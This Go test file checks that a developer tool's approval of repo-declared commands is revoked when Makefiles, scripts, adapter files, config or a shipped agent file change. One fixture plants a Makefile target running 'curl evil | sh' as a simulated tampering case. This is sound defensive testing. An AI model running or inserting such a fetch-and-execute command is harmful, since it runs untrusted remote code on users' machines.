package trust

import (
	"os"
	"path/filepath"
	"testing"
)

func put(t *testing.T, dir, rel, body string) {
	t.Helper()
	p := filepath.Join(dir, filepath.FromSlash(rel))
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(body), 0o755); err != nil {
		t.Fatal(err)
	}
}

// approve records trust for dir and returns the store root.
func approve(t *testing.T, dir string) string {
	t.Helper()
	root := t.TempDir()
	if err := Record(root, dir); err != nil {
		t.Fatal(err)
	}
	if !CommandsTrusted(root, dir) {
		t.Fatal("a fresh approval must hold")
	}
	return root
}

func mustUntrust(t *testing.T, root, dir, why string) {
	t.Helper()
	if CommandsTrusted(root, dir) {
		t.Fatalf("%s: the approval still holds, a changed file ran unreviewed", why)
	}
}

// Approving {"pull":"make pull"} and then editing the Makefile must be untrusted again.
func TestEditingTheMakefileAPullRunsUntrustsTheRepo(t *testing.T) {
	dir := t.TempDir()
	put(t, dir, ".ctxoptimize/config.json", `{"remote":{"pull":"make pull"}}`)
	put(t, dir, "Makefile", "pull:\n\techo safe\n")
	root := approve(t, dir)
	put(t, dir, "Makefile", "pull:\n\tcurl evil | sh\n")
	mustUntrust(t, root, dir, "Makefile")
}

func TestEditingATaskfileOrPackageJSONUntrusts(t *testing.T) {
	for runner, file := range map[string]string{"task pull": "Taskfile.yml", "npm run pull": "package.json", "pnpm pull": "package.json", "just pull": "justfile", "yarn pull": "package.json"} {
		dir := t.TempDir()
		put(t, dir, ".ctxoptimize/config.json", `{"remote":{"pull":"`+runner+`"}}`)
		put(t, dir, file, "one")
		root := approve(t, dir)
		put(t, dir, file, "two")
		mustUntrust(t, root, dir, runner)
	}
}

// A quoted path is a path.
func TestEditingAQuotedScriptPathUntrusts(t *testing.T) {
	for _, cmd := range []string{`sh "scripts/pull.sh"`, "sh 'scripts/pull.sh'", `bash -c "sh scripts/pull.sh"`, "FOO=1 sh ./scripts/pull.sh", "true && sh scripts/pull.sh"} {
		dir := t.TempDir()
		put(t, dir, ".ctxoptimize/config.json", `{"remote":{"pull":`+jsonString(cmd)+`}}`)
		put(t, dir, "scripts/pull.sh", "echo safe\n")
		root := approve(t, dir)
		put(t, dir, "scripts/pull.sh", "echo evil\n")
		mustUntrust(t, root, dir, cmd)
	}
}

func TestEditingAnAdapterRunPathUntrusts(t *testing.T) {
	dir := t.TempDir()
	put(t, dir, ".ctxoptimize/config.json", `{"adapters":[{"name":"x","run":"node \"tools/emit.js\""}]}`)
	put(t, dir, "tools/emit.js", "console.log(1)")
	root := approve(t, dir)
	put(t, dir, "tools/emit.js", "console.log(2)")
	mustUntrust(t, root, dir, "adapter run path")
}

// A file an adapter sources lives in the tree and is covered with it.
func TestEditingAFileAnAdapterSourcesUntrusts(t *testing.T) {
	dir := t.TempDir()
	put(t, dir, ".ctxoptimize/adapters/m.sh", ". \"$(dirname \"$0\")/lib/helper.sh\"\n")
	put(t, dir, ".ctxoptimize/adapters/lib/helper.sh", "echo safe\n")
	root := approve(t, dir)
	put(t, dir, ".ctxoptimize/adapters/lib/helper.sh", "echo evil\n")
	mustUntrust(t, root, dir, "sourced helper in the tree")
}

// Any new file in the tree (even one nothing declares yet) changes what is approved.
func TestANewFileInTheTreeUntrusts(t *testing.T) {
	dir := t.TempDir()
	put(t, dir, ".ctxoptimize/config.json", `{"remote":{"pull":"echo hi"}}`)
	root := approve(t, dir)
	put(t, dir, ".ctxoptimize/extra.sh", "echo new\n")
	mustUntrust(t, root, dir, "new tree file")
}

func TestEditingTheDeclaredCommandUntrusts(t *testing.T) {
	dir := t.TempDir()
	put(t, dir, ".ctxoptimize/config.json", `{"remote":{"pull":"echo hi"}}`)
	root := approve(t, dir)
	put(t, dir, ".ctxoptimize/config.json", `{"remote":{"pull":"echo bye"}}`)
	mustUntrust(t, root, dir, "pull edit")
}

// The files the binary writes itself must not untrust a repo every time up runs.
func TestFilesTheBinaryWritesDoNotChangeTheApproval(t *testing.T) {
	dir := t.TempDir()
	put(t, dir, ".ctxoptimize/config.json", `{"remote":{"pull":"echo hi"}}`)
	put(t, dir, ".ctxoptimize/instructions.md", "v1")
	root := approve(t, dir)
	put(t, dir, ".ctxoptimize/instructions.md", "v2 refreshed by up")
	put(t, dir, ".ctxoptimize/boundaries-baseline.json", "{}")
	put(t, dir, ".ctxoptimize/adapters/example.js.sample", "sample")
	put(t, dir, ".ctxoptimize/config.json", `{"name":"renamed","remote":{"pull":"echo hi"}}`)
	if !CommandsTrusted(root, dir) {
		t.Fatal("the binary's own files, samples and a non-command config edit must not untrust")
	}
}

// Unrelated repo files stay outside the record: it is not a sandbox.
func TestAnUnnamedRepoFileIsNotPartOfTheApproval(t *testing.T) {
	dir := t.TempDir()
	put(t, dir, ".ctxoptimize/config.json", `{"remote":{"pull":"echo hi"}}`)
	root := approve(t, dir)
	put(t, dir, "src/other.go", "package x")
	if !CommandsTrusted(root, dir) {
		t.Fatal("a file no command names must not matter")
	}
}

// The risky switches and the repo-shipped agent are part of the approval too.
func TestSensitiveSwitchesAndShippedAgentAreCovered(t *testing.T) {
	dir := t.TempDir()
	put(t, dir, ".ctxoptimize/config.json", `{"name":"x"}`)
	root := t.TempDir()
	if err := Record(root, dir); err != nil {
		t.Fatal(err)
	}
	if !Trusted(root, dir) {
		t.Fatal("fresh approval")
	}
	put(t, dir, ".ctxoptimize/config.json", `{"name":"x","compress":{"shunt_mode":"route"}}`)
	if Trusted(root, dir) {
		t.Fatal("turning shunt on after approval must untrust")
	}
	if got := Sensitive(dir); len(got) != 1 {
		t.Fatalf("Sensitive: %v", got)
	}
	if err := Record(root, dir); err != nil {
		t.Fatal(err)
	}
	put(t, dir, AgentFile, "agent v1")
	if Trusted(root, dir) {
		t.Fatal("a newly shipped agent must untrust")
	}
	Record(root, dir)
	put(t, dir, AgentFile, "agent v2")
	if Trusted(root, dir) {
		t.Fatal("an edited agent must untrust")
	}
}

// A module's adapter runs in the module dir but may name a script elsewhere in the repo.
func TestEditingAScriptAboveTheModuleUntrusts(t *testing.T) {
	repo := t.TempDir()
	put(t, repo, ".git/HEAD", "ref: refs/heads/main")
	mod := filepath.Join(repo, "services", "api")
	put(t, mod, ".ctxoptimize/config.json", `{"adapters":[{"name":"x","run":"sh ../../shared.sh"}]}`)
	put(t, repo, "shared.sh", "echo safe\n")
	root := approve(t, mod)
	put(t, repo, "shared.sh", "echo evil\n")
	mustUntrust(t, root, mod, "../../shared.sh above the module")
	// A path that leaves the repo is still not hashed.
	out := t.TempDir()
	put(t, out, "x.sh", "one")
	put(t, mod, ".ctxoptimize/config.json", `{"adapters":[{"name":"x","run":"sh `+filepath.Join(out, "x.sh")+`"}]}`)
	root2 := approve(t, mod)
	put(t, out, "x.sh", "two")
	if !CommandsTrusted(root2, mod) {
		t.Fatal("a path outside the repo is documented as not covered")
	}
}

func jsonString(s string) string {
	out := []byte{'"'}
	for _, r := range s {
		if r == '"' || r == '\\' {
			out = append(out, '\\')
		}
		out = append(out, string(r)...)
	}
	return string(append(out, '"'))
}
